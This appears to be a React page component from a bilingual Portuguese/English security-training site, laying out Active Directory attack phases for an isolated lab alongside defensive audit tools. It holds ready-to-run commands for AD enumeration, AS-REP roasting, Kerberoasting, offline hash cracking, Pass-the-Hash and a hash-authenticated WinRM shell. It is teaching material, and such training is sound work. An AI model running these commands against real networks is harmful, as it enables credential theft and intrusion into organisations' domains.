import ToolPhasesPage, { type Phase } from "../components/ToolPhasesPage";
import { Network, KeyRound, Map, ShieldAlert } from "lucide-react";

const PHASES: Phase[] = [
  {
    id: "enum", pt: "Enumeração AD", en: "AD enumeration",
    icon: Network, accent: "primary",
    items: [
      { tool: "bloodhound-ce", cmd: "bloodhound-python -u low -p Pass -d corp.local -c All -ns 10.0.0.10", pt: "Recolha de dados AD (versão Community Edition)", en: "AD data collection (Community Edition)", level: "intermedio" },
      { tool: "ldapsearch", cmd: "ldapsearch -x -H ldap://dc01 -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName", pt: "Enumeração LDAP base", en: "Basic LDAP enumeration", level: "basico" },
      { tool: "adexplorer", cmd: "# Sysinternals AdExplorer (freeware Microsoft)", pt: "Browser AD GUI — leitura segura", en: "GUI AD browser — safe read", level: "basico" },
    ],
  },
  {
    id: "kerberos", pt: "Ataques a Kerberos (lab)", en: "Kerberos attacks (lab)",
    icon: KeyRound, accent: "accent",
    items: [
      { tool: "impacket-GetNPUsers", cmd: "GetNPUsers.py corp.local/ -no-pass -usersfile users.txt", pt: "AS-REP Roasting (utilizadores sem pré-auth)", en: "AS-REP Roasting (users without pre-auth)", level: "intermedio" },
      { tool: "impacket-GetUserSPNs", cmd: "GetUserSPNs.py corp.local/low:Pass -request", pt: "Kerberoasting (extrai TGS de contas de serviço)", en: "Kerberoasting (extract TGS for service accounts)", level: "intermedio" },
      { tool: "hashcat", cmd: "hashcat -m 13100 tgs.hash wordlist.txt", pt: "Quebra offline de TGS Kerberoast", en: "Offline cracking of Kerberoast TGS", level: "intermedio" },
    ],
  },
  {
    id: "lateral", pt: "Movimento lateral (lab)", en: "Lateral movement (lab)",
    icon: Map, accent: "accent",
    items: [
      { tool: "crackmapexec", cmd: "crackmapexec smb 10.0.0.0/24 -u user -H NThash", pt: "Pass-the-Hash em rede lab isolada", en: "Pass-the-Hash on isolated lab network", level: "avancado" },
      { tool: "evil-winrm", cmd: "evil-winrm -i 10.0.0.20 -u user -H NThash", pt: "Shell WinRM autenticado por hash", en: "WinRM shell authenticated by hash", level: "intermedio" },
    ],
  },
  {
    id: "defense", pt: "Defesa & visibilidade", en: "Defense & visibility",
    icon: ShieldAlert, accent: "primary",
    items: [
      { tool: "pingcastle", cmd: "PingCastle.exe --healthcheck --server dc01", pt: "Auditoria gratuita de postura AD", en: "Free AD posture audit", level: "basico" },
      { tool: "purpleknight", cmd: "# Semperis PurpleKnight (freeware)", pt: "Detecção de indicadores de exposição AD", en: "AD exposure indicators detection", level: "basico" },
    ],
  },
];

export default function AdAttacksPage() {
  return (
    <ToolPhasesPage
      toolKey="ad-attacks"
      eyebrow="OffSec · Active Directory"
      titlePt="Active Directory Attacks (Lab)"
      titleEn="Active Directory Attacks (Lab)"
      descriptionPt="Cenários AD em laboratório isolado: enumeração, AS-REP/Kerberoast, movimento lateral e auditoria defensiva. 100% open-source / freeware."
      descriptionEn="AD scenarios in isolated lab: enumeration, AS-REP/Kerberoast, lateral movement and defensive audit. 100% open-source / freeware."
      phases={PHASES}
    />
  );
}
